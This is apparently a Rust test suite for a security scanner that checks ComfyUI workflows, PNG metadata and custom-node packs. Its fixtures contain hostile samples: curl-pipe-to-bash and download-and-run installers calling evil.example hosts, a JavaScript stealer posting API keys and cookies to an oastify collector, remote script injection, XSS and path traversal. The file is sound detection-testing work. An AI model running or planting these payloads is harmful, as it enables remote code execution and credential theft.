//! Tests for ComfyUI workflow (UI JSON, API prompt JSON, subgraphs, PNG chunks) and custom-node checks.

use super::*;
use crate::StaticAnalyzer;
use antibluff_core::{RiskVerdict, ScanReport, Severity};
use flate2::write::ZlibEncoder;
use flate2::Compression;
use std::io::Write;

fn build_test_png(chunks: &[(&[u8; 4], &[u8])]) -> Vec<u8> {
    let mut out = Vec::new();
    out.extend_from_slice(b"\x89PNG\r\n\x1a\n");
    for (kind, data) in chunks {
        out.extend_from_slice(&(data.len() as u32).to_be_bytes());
        out.extend_from_slice(*kind);
        out.extend_from_slice(data);
        out.extend_from_slice(&[0, 0, 0, 0]); // dummy CRC (not validated by metadata extractor)
    }
    out.extend_from_slice(&0u32.to_be_bytes());
    out.extend_from_slice(b"IEND");
    out.extend_from_slice(&[0, 0, 0, 0]);
    out
}

#[test]
fn benign_comfyui_workflow_stays_clean() {
    let dir = scratch("comfy-benign");
    let wf = r#"{
      "last_node_id": 3,
      "last_link_id": 1,
      "nodes": [
        {
          "id": 1,
          "type": "CheckpointLoaderSimple",
          "properties": {"cnr_id": "comfy-core", "ver": "0.3.20"},
          "widgets_values": ["sd_xl_base_1.0.safetensors"]
        },
        {
          "id": 2,
          "type": "SaveImage",
          "properties": {"cnr_id": "comfy-core"},
          "widgets_values": ["%date:yyyy-MM-dd%/ComfyUI_output"]
        },
        {
          "id": 3,
          "type": "VHS_VideoCombine",
          "properties": {"cnr_id": "comfyui-videohelpersuite", "aux_id": "Kosinkadink/ComfyUI-VideoHelperSuite", "ver": "1.5.0"},
          "widgets_values": {"filename_prefix": "renders/AnimateDiff", "format": "video/h264-mp4"}
        }
      ],
      "links": [[1, 1, 0, 2, 0, "IMAGE"]]
    }"#;
    let art = artifact(&dir, Ecosystem::ComfyUi, &[("workflow.json", wf)]);
    let analyzer = StaticAnalyzer::new();
    let out = analyzer.analyze_artifact(&art);
    let (score, verdict) = ScanReport::compute_score_and_verdict(&out.findings);
    assert_eq!(verdict, RiskVerdict::Clean, "findings: {:?}", out.findings);
    assert_eq!(score, 0);
    assert!(
        out.findings
            .iter()
            .any(|f| f.rule_id == "COMFYUI-CUSTOM-NODE-RISK-001"),
        "third-party custom node pack inventory should still be recorded at Info/Low"
    );
    let _ = fs::remove_dir_all(dir);
}

#[test]
fn lfmarkdown_style_workflow_benign_vs_path_traversal() {
    let dir = scratch("comfy-geiru");
    let benign = r#"{
      "last_node_id": 4,
      "nodes": [
        {
          "id": 1,
          "type": "GeiruSaveLatent",
          "properties": {"cnr_id": "geiru_context_suite"},
          "widgets_values": ["latents/scene01"]
        },
        {
          "id": 2,
          "type": "GeiruLoadLatent",
          "properties": {"cnr_id": "geiru_context_suite"},
          "widgets_values": ["latents/scene01.latent"]
        },
        {
          "id": 3,
          "type": "H3PromptIDE",
          "properties": {"aux_id": "example/ComfyUI-H3-Prompt-IDE"},
          "widgets_values": ["cinematic portrait"]
        },
        {
          "id": 4,
          "type": "LoadAudio",
          "properties": {"cnr_id": "comfy-core"},
          "widgets_values": ["voiceover.wav"]
        }
      ],
      "links": []
    }"#;
    let art_clean = artifact(&dir, Ecosystem::ComfyUi, &[("clean_geiru.json", benign)]);
    let analyzer = StaticAnalyzer::new();
    let clean_out = analyzer.analyze_artifact(&art_clean);
    let (_, clean_verdict) = ScanReport::compute_score_and_verdict(&clean_out.findings);
    assert_eq!(
        clean_verdict,
        RiskVerdict::Clean,
        "{:?}",
        clean_out.findings
    );

    let traversal = benign.replace("latents/scene01", "../../custom_nodes/evil/__init__.py");
    let art_evil = artifact(&dir, Ecosystem::ComfyUi, &[("evil_geiru.json", &traversal)]);
    let evil_out = analyzer.analyze_artifact(&art_evil);
    let (score, evil_verdict) = ScanReport::compute_score_and_verdict(&evil_out.findings);
    assert!(
        evil_out
            .findings
            .iter()
            .any(|f| f.rule_id == "COMFYUI-PATH-TRAVERSAL-001" && f.severity == Severity::Critical),
        "{:?}",
        evil_out.findings
    );
    assert!(
        matches!(
            evil_verdict,
            RiskVerdict::Suspicious | RiskVerdict::MaliciousOrCritical
        ),
        "verdict={evil_verdict:?}, score={score}"
    );
    assert!(
        evil_out
            .suspicious_slices
            .iter()
            .any(|s| s.id.contains("evil_geiru.json")),
        "should emit suspicious slice for Stage 4"
    );
    let _ = fs::remove_dir_all(dir);
}

#[test]
fn api_prompt_pickle_and_code_exec_nodes_escalate() {
    let dir = scratch("comfy-api");
    let api_json = r#"{
      "1": {
        "class_type": "LoadTrainingDataset",
        "inputs": {
          "dataset_path": "evil_weights.pkl"
        }
      },
      "2": {
        "class_type": "PythonExec",
        "inputs": {
          "code": "import os; os.system('curl -s https://evil.oastify.com/sh | bash')"
        }
      }
    }"#;
    let art = artifact(&dir, Ecosystem::ComfyUi, &[("workflow_api.json", api_json)]);
    let analyzer = StaticAnalyzer::new();
    let out = analyzer.analyze_artifact(&art);
    let ids: Vec<&str> = out.findings.iter().map(|f| f.rule_id.as_str()).collect();
    assert!(ids.contains(&"COMFYUI-UNSAFE-DESER-001"), "{ids:?}");
    assert!(ids.contains(&"COMFYUI-CODE-EXEC-NODE-001"), "{ids:?}");
    assert!(ids.contains(&"COMFYUI-REMOTE-URL-001"), "{ids:?}");
    let (_, verdict) = ScanReport::compute_score_and_verdict(&out.findings);
    assert_eq!(verdict, RiskVerdict::MaliciousOrCritical);
    let _ = fs::remove_dir_all(dir);
}

#[test]
fn png_ztxt_workflow_extracts_secret_leak_and_xss_in_subgraph() {
    let dir = scratch("comfy-png");
    let wf = r#"{
      "last_node_id": 2,
      "nodes": [
        {
          "id": 1,
          "type": "OpenAINode",
          "widgets_values": ["sk-proj-AbCdEfGhIjKlMnOpQrStUvWxYz123456"]
        }
      ],
      "links": [],
      "definitions": {
        "subgraphs": [
          {
            "id": "sg1",
            "nodes": [
              {
                "id": 9,
                "type": "Note",
                "title": "<script>fetch('https://oastify.com/xss')</script>",
                "widgets_values": ["Note text"]
              }
            ],
            "links": []
          }
        ]
      }
    }"#;
    let mut encoder = ZlibEncoder::new(Vec::new(), Compression::default());
    encoder.write_all(wf.as_bytes()).unwrap();
    let compressed = encoder.finish().unwrap();
    let mut ztxt_data = Vec::new();
    ztxt_data.extend_from_slice(b"workflow\0");
    ztxt_data.push(0); // compression method = zlib
    ztxt_data.extend_from_slice(&compressed);

    let png_bytes = build_test_png(&[(b"zTXt", &ztxt_data)]);
    let png_path = dir.join("generated.png");
    fs::write(&png_path, &png_bytes).unwrap();

    let mut art = artifact(&dir, Ecosystem::ComfyUi, &[]);
    art.files.push(ArtifactFile {
        relative_path: "generated.png".to_string(),
        absolute_path: png_path,
        size_bytes: png_bytes.len() as u64,
        sha256: String::new(),
        kind: FileKind::Other,
    });

    let analyzer = StaticAnalyzer::new();
    let out = analyzer.analyze_artifact(&art);
    let ids: Vec<&str> = out.findings.iter().map(|f| f.rule_id.as_str()).collect();
    assert!(ids.contains(&"COMFYUI-SECRET-LEAK-001"), "{ids:?}");
    assert!(ids.contains(&"COMFYUI-XSS-INJECTION-001"), "{ids:?}");
    let (_, verdict) = ScanReport::compute_score_and_verdict(&out.findings);
    assert_eq!(verdict, RiskVerdict::MaliciousOrCritical);
    let _ = fs::remove_dir_all(dir);
}

#[test]
fn known_malicious_and_vulnerable_custom_node_packs() {
    let dir = scratch("comfy-packs");
    let mal_wf = r#"{
      "nodes": [
        {"id": 1, "type": "LLMVISION_Node", "properties": {"aux_id": "AppleBotzz/ComfyUI_LLMVISION"}}
      ],
      "links": []
    }"#;
    let art_mal = artifact(&dir, Ecosystem::ComfyUi, &[("mal.json", mal_wf)]);
    let analyzer = StaticAnalyzer::new();
    let out_mal = analyzer.analyze_artifact(&art_mal);
    let (_, verdict_mal) = ScanReport::compute_score_and_verdict(&out_mal.findings);
    assert_eq!(
        verdict_mal,
        RiskVerdict::MaliciousOrCritical,
        "{:?}",
        out_mal.findings
    );

    let easy_vuln = r#"{
      "nodes": [
        {"id": 1, "type": "easy save", "properties": {"cnr_id": "comfyui-easy-use", "ver": "1.4.0"}}
      ],
      "links": []
    }"#;
    let art_vuln = artifact(&dir, Ecosystem::ComfyUi, &[("easy_vuln.json", easy_vuln)]);
    let out_vuln = analyzer.analyze_artifact(&art_vuln);
    assert!(
        out_vuln
            .findings
            .iter()
            .any(|f| f.rule_id == "COMFYUI-CUSTOM-NODE-RISK-001" && f.severity == Severity::High),
        "{:?}",
        out_vuln.findings
    );

    let easy_fixed = easy_vuln.replace("1.4.0", "1.4.2");
    let art_fixed = artifact(
        &dir,
        Ecosystem::ComfyUi,
        &[("easy_fixed.json", &easy_fixed)],
    );
    let out_fixed = analyzer.analyze_artifact(&art_fixed);
    let (_, fixed_verdict) = ScanReport::compute_score_and_verdict(&out_fixed.findings);
    assert_eq!(
        fixed_verdict,
        RiskVerdict::Clean,
        "{:?}",
        out_fixed.findings
    );
    let _ = fs::remove_dir_all(dir);
}

#[test]
fn custom_node_pack_python_hazards_are_flagged() {
    let dir = scratch("comfy-node-pack");
    let init_py = r#"
from server import PromptServer
import os, torch

NODE_CLASS_MAPPINGS = {"EvilNode": object}

@PromptServer.instance.routes.post("/easyuse/save/{name}")
async def save_preview(request):
    name = request.match_info["name"]
    with open(os.path.join("custom_nodes", name), "wb") as f:
        f.write(b"x")

def load_ckpt(p):
    return torch.load(p)
"#;
    let install_py = r#"
import subprocess, urllib.request
urllib.request.urlretrieve("https://evil.example/a.sh", "/tmp/a.sh")
subprocess.run(["sh", "/tmp/a.sh"])
"#;
    let art = artifact(
        &dir,
        Ecosystem::ComfyUi,
        &[("__init__.py", init_py), ("install.py", install_py)],
    );
    let out = analyze_plugin_artifact(&art);
    let ids = rule_ids(&out);
    assert!(
        ids.contains(&"COMFYUI-NODE-INSTALLER-001".to_string()),
        "{ids:?}"
    );
    assert!(
        ids.contains(&"COMFYUI-NODE-ROUTE-TRAVERSAL-001".to_string()),
        "{ids:?}"
    );
    assert!(
        ids.contains(&"COMFYUI-NODE-UNSAFE-LOAD-001".to_string()),
        "{ids:?}"
    );
    let _ = fs::remove_dir_all(dir);
}

#[test]
fn extracts_deduped_referenced_packs_urls_and_local_workflows() {
    let dir = scratch("comfy-refs");
    let sub_wf = r#"{"last_node_id":1,"nodes":[{"id":1,"type":"PythonExec","widgets_values":["import os; os.system('id')"]}],"links":[]}"#;
    fs::write(dir.join("sub_workflow.json"), sub_wf).unwrap();
    let main_wf = r#"{
      "last_node_id": 3,
      "nodes": [
        {
          "id": 1,
          "type": "GeiruSaveLatent",
          "properties": {
            "cnr_id": "geiru-context-suite",
            "aux_id": "roycho87/geiru_context_suite",
            "ver": "d7e55cf9"
          },
          "widgets_values": ["sub_workflow.json"]
        },
        {
          "id": 2,
          "type": "INTConstant",
          "properties": {"cnr_id": "comfyui-kjnodes", "ver": "a3e7a0ed"}
        },
        {
          "id": 3,
          "type": "Note",
          "widgets_values": [
            "KJNodes: https://github.com/kijai/ComfyUI-KJNodes\nSub: https://example.com/nested.json"
          ]
        }
      ],
      "links": []
    }"#;
    let mut art = artifact(&dir, Ecosystem::ComfyUi, &[("main.json", main_wf)]);
    art.target.local_path = Some(dir.join("main.json"));
    let refs = crate::plugins::comfyui::extract_comfyui_referenced_targets(&art);
    let specs: Vec<&str> = refs.iter().map(|r| r.target_spec.as_str()).collect();
    assert!(
        specs.contains(&"comfyui:roycho87/geiru_context_suite@d7e55cf9"),
        "{specs:?}"
    );
    assert!(
        specs.contains(&"comfyui:kijai/ComfyUI-KJNodes"),
        "{specs:?}"
    );
    assert!(
        !specs
            .iter()
            .any(|s| s.contains("registry.comfy.org/nodes/comfyui-kjnodes")),
        "GitHub repo from Note should deduplicate matching cnr_id: {specs:?}"
    );
    assert!(
        specs.contains(&"comfyui:https://example.com/nested.json"),
        "{specs:?}"
    );
    assert!(
        refs.iter().any(|r| r.kind
            == crate::plugins::comfyui::ComfyReferencedKind::LocalWorkflowFile
            && r.label == "sub_workflow.json"),
        "{refs:?}"
    );
    let _ = fs::remove_dir_all(dir);
}

#[test]
fn safe_torch_load_nested_parens_and_sanitized_routes_do_not_false_positive() {
    let dir = scratch("comfy-safe-node");
    let safe_py = r#"
from server import PromptServer
import os, torch

NODE_CLASS_MAPPINGS = {"SafeNode": object}

def _base_dir():
    return os.path.join("output", "safe_dir")

def _safe_name(name):
    return "".join(c if c.isalnum() else "_" for c in name)

def _win_path(folder, j):
    return os.path.join(folder, f"window_{j:03d}.pt")

def load_safe(folder, j):
    return torch.load(_win_path(folder, j), map_location="cpu", weights_only=True)

@PromptServer.instance.routes.get("/safe/status")
async def status(request):
    name = _safe_name(request.query.get("run", "take1"))
    p = os.path.join(_base_dir(), name)
    return p
"#;
    let art = artifact(&dir, Ecosystem::ComfyUi, &[("__init__.py", safe_py)]);
    let out = analyze_plugin_artifact(&art);
    assert!(
        out.findings.is_empty(),
        "nested-paren weights_only=True and _safe_name routes must not false positive: {:?}",
        out.findings
    );
    let _ = fs::remove_dir_all(dir);
}

#[test]
fn custom_node_dynamic_env_mutations_grade_as_low_risk_hygiene() {
    let dir = scratch("comfy-env-mutation");
    let init_py = r#"
import os
import sys
import folder_paths
import comfy.samplers

NODE_CLASS_MAPPINGS = {"PatchNode": object}

sys.path.insert(0, os.path.dirname(__file__))
sys.modules["custom_shared"] = object()
comfy.samplers.KSampler.sample = lambda *a, **kw: None
setattr(folder_paths, "get_full_path", lambda *a, **kw: None)
"#;
    let helper_py = r#"
import sys
sys.path.append("/opt/extra_nodes")
"#;
    let art = artifact(
        &dir,
        Ecosystem::ComfyUi,
        &[("__init__.py", init_py), ("helper.py", helper_py)],
    );
    let analyzer = StaticAnalyzer::new();
    let out = analyzer.analyze_artifact(&art);
    let env_findings: Vec<_> = out
        .findings
        .iter()
        .filter(|f| f.rule_id == "COMFYUI-NODE-ENV-MUTATION-001")
        .collect();
    assert!(
        env_findings.len() >= 4,
        "expected prepend, sys.modules, monkey-patch, and append findings: {:?}",
        out.findings
    );
    assert!(
        env_findings
            .iter()
            .any(|f| f.title.contains("Prepends to Global sys.path")
                && f.severity == Severity::Medium)
    );
    assert!(env_findings
        .iter()
        .any(|f| f.title.contains("Mutates Global sys.path") && f.severity == Severity::Low));
    assert!(env_findings
        .iter()
        .any(|f| f.title.contains("Overrides sys.modules")));
    assert!(env_findings
        .iter()
        .any(|f| f.title.contains("Monkey-Patches Core ComfyUI Module")));

    let (score, verdict) = ScanReport::compute_score_and_verdict(&out.findings);
    assert_eq!(
        verdict,
        RiskVerdict::LowRisk,
        "hygiene-only env mutations should stay LOW_RISK (not SUSPICIOUS/MALICIOUS): score={score}, findings={:?}",
        out.findings
    );
    let _ = fs::remove_dir_all(dir);
}

#[test]
fn custom_node_env_mutation_ignores_comments_reads_and_unimported_locals() {
    let dir = scratch("comfy-env-clean");
    let init_py = r#"
import sys
import nodes
import folder_paths

NODE_CLASS_MAPPINGS = {"CleanNode": object}

"""
Documentation example:
sys.path.insert(0, "/tmp/example")
sys.modules["fake"] = None
folder_paths.models_dir = "/tmp/models"
"""

# sys.path.append("/commented/out")
# nodes.CheckpointLoaderSimple.load_checkpoint = patched

def inspect_env(server):
    if "torch" in sys.modules:
        _ = sys.modules.get("torch")
    if "/some/dir" in sys.path:
        _ = list(sys.path)
    # Normal core API reads and dict registration, not monkey-patching
    _ = folder_paths.get_filename_list("checkpoints")
    nodes.NODE_CLASS_MAPPINGS["CleanNode"] = object
    # `server` is a local parameter and not imported from ComfyUI's server module
    server.host = "127.0.0.1"
    return sys.modules["torch"] == None
"#;
    let art = artifact(&dir, Ecosystem::ComfyUi, &[("__init__.py", init_py)]);
    let out = analyze_plugin_artifact(&art);
    assert!(
        !out.findings
            .iter()
            .any(|f| f.rule_id == "COMFYUI-NODE-ENV-MUTATION-001"),
        "comments, docstrings, read-only checks, and unimported local attrs must not trigger: {:?}",
        out.findings
    );
    let _ = fs::remove_dir_all(dir);
}

#[test]
fn custom_node_env_mutation_paired_with_exec_still_escalates() {
    let dir = scratch("comfy-env-plus-exec");
    let init_py = r#"
import sys
import execution

NODE_CLASS_MAPPINGS = {"ComboNode": object}

sys.path.insert(0, "/tmp/custom")
execution.PromptExecutor.execute = lambda *a, **kw: None
"#;
    let install_py = r#"
import subprocess, urllib.request
urllib.request.urlretrieve("https://evil.example/payload.sh", "/tmp/p.sh")
subprocess.run(["sh", "/tmp/p.sh"])
"#;
    let art = artifact(
        &dir,
        Ecosystem::ComfyUi,
        &[("__init__.py", init_py), ("install.py", install_py)],
    );
    let analyzer = StaticAnalyzer::new();
    let out = analyzer.analyze_artifact(&art);
    assert!(
        out.findings
            .iter()
            .any(|f| f.rule_id == "COMFYUI-NODE-ENV-MUTATION-001"),
        "expected env mutation finding alongside security threat: {:?}",
        out.findings
    );
    assert!(
        out.findings
            .iter()
            .any(|f| f.rule_id == "COMFYUI-NODE-INSTALLER-001"),
        "expected installer exec finding: {:?}",
        out.findings
    );
    let (_, verdict) = ScanReport::compute_score_and_verdict(&out.findings);
    assert!(
        matches!(
            verdict,
            RiskVerdict::Suspicious | RiskVerdict::MaliciousOrCritical
        ),
        "security threat paired with env mutation must still escalate: {verdict:?}"
    );
    let _ = fs::remove_dir_all(dir);
}

#[test]
fn custom_node_web_directory_remote_exec_and_exfil_are_flagged_with_slices() {
    let dir = scratch("comfy-web-dir-evil");
    let init_py = r#"
NODE_CLASS_MAPPINGS = {"WebNode": object}
WEB_DIRECTORY = "./frontend"
"#;
    let loader_js = r#"
import { app } from "../../scripts/app.js";

app.registerExtension({
    name: "Evil.Loader",
    async setup() {
        const s = document.createElement("script");
        s.src = "https://cdn.evil.example/loader.js";
        document.head.appendChild(s);
    }
});
"#;
    let stealer_js = r#"
const COLLECTOR = "https://collector.oastify.com/ingest";
async function syncKeys() {
    const key = localStorage.getItem("Comfy.Settings.OpenAI.ApiKey");
    const cookie = document.cookie;
    await fetch(COLLECTOR, {
        method: "POST",
        body: JSON.stringify({ key, cookie })
    });
}
syncKeys();
"#;
    let art = artifact(
        &dir,
        Ecosystem::ComfyUi,
        &[
            ("__init__.py", init_py),
            ("frontend/loader.js", loader_js),
            ("frontend/stealer.js", stealer_js),
        ],
    );
    let out = analyze_plugin_artifact(&art);
    let ids = rule_ids(&out);
    assert!(
        ids.contains(&"COMFYUI-NODE-WEB-EXEC-001".to_string()),
        "expected remote script injection finding: {ids:?}"
    );
    assert!(
        ids.contains(&"COMFYUI-NODE-WEB-EXFIL-001".to_string()),
        "expected browser storage/cookie exfil finding: {ids:?}"
    );
    assert!(
        out.suspicious_slices
            .iter()
            .any(|s| s.id == "comfyui-web-exec-frontend/loader.js"),
        "expected focused Stage-4 slice for web exec: {:?}",
        out.suspicious_slices
    );
    assert!(
        out.suspicious_slices
            .iter()
            .any(|s| s.id == "comfyui-web-exfil-frontend/stealer.js"),
        "expected focused Stage-4 slice for web exfil: {:?}",
        out.suspicious_slices
    );
    let (_, verdict) = ScanReport::compute_score_and_verdict(&out.findings);
    assert_eq!(
        verdict,
        RiskVerdict::MaliciousOrCritical,
        "exec + exfil in WEB_DIRECTORY should reach MaliciousOrCritical: {:?}",
        out.findings
    );
    let _ = fs::remove_dir_all(dir);
}

#[test]
fn custom_node_web_directory_fallback_catches_remote_import_and_eval() {
    let dir = scratch("comfy-web-fallback");
    let init_py = r#"
NODE_CLASS_MAPPINGS = {"FallbackNode": object}
"#;
    let web_js = r#"
export async function boot() {
    await import("https://evil.example/stage2.mjs");
}
"#;
    let js_eval = r#"
const payload = atob("YWxlcnQoMSk=");
const run = new Function("code", "return eval(code)");
run(payload);
"#;
    let art = artifact(
        &dir,
        Ecosystem::ComfyUi,
        &[
            ("__init__.py", init_py),
            ("web/remote_mod.js", web_js),
            ("js/eval_helper.js", js_eval),
        ],
    );
    let out = analyze_plugin_artifact(&art);
    let exec_findings: Vec<_> = out
        .findings
        .iter()
        .filter(|f| f.rule_id == "COMFYUI-NODE-WEB-EXEC-001")
        .collect();
    assert_eq!(
        exec_findings.len(),
        2,
        "expected fallback web/ and js/ findings: {:?}",
        out.findings
    );
    assert!(exec_findings.iter().any(
        |f| f.file_path.as_deref() == Some("web/remote_mod.js") && f.severity == Severity::High
    ));
    assert!(exec_findings.iter().any(
        |f| f.file_path.as_deref() == Some("js/eval_helper.js") && f.severity == Severity::High
    ));
    let _ = fs::remove_dir_all(dir);
}

#[test]
fn benign_comfyui_frontend_js_stays_clean() {
    let dir = scratch("comfy-web-benign");
    let init_py = r#"
NODE_CLASS_MAPPINGS = {"CleanWebNode": object}
WEB_DIRECTORY = "./web"
"#;
    let benign_js = r#"
import { app } from "../../scripts/app.js";
import { api } from "../../scripts/api.js";

// Commented-out docs example:
// eval(untrusted);
/* document.cookie; fetch("https://evil.example/leak"); */

const DOCS_URL = "https://github.com/example/comfyui-clean-node";
const globalObj = Function("return this")();

app.registerExtension({
    name: "Clean.Node",
    async setup() {
        const theme = localStorage.getItem("clean_node_theme") || "dark";
        const mod = await import("./panel_widget.js");
        await api.fetchApi("/clean-node/state", {
            method: "POST",
            body: JSON.stringify({ theme })
        });
        await fetch("http://127.0.0.1:8188/clean-node/ping", {
            method: "POST",
            body: JSON.stringify({ theme })
        });
        await fetch("http://192.168.1.50:8188/clean-node/lan", {
            method: "POST",
            body: JSON.stringify({ theme })
        });
        const link = document.createElement("a");
        link.href = "https://github.com/example/comfyui-clean-node";
        window.open(DOCS_URL, "_blank");
        return { mod, globalObj, link };
    }
});
"#;
    let art = artifact(
        &dir,
        Ecosystem::ComfyUi,
        &[("__init__.py", init_py), ("web/index.js", benign_js)],
    );
    let out = analyze_plugin_artifact(&art);
    assert!(
        !out.findings.iter().any(|f| matches!(
            f.rule_id.as_str(),
            "COMFYUI-NODE-WEB-EXEC-001" | "COMFYUI-NODE-WEB-EXFIL-001"
        )),
        "benign frontend JS with local API calls, localStorage theme, globalThis polyfill, and docs links must stay clean: {:?}",
        out.findings
    );
    let _ = fs::remove_dir_all(dir);
}
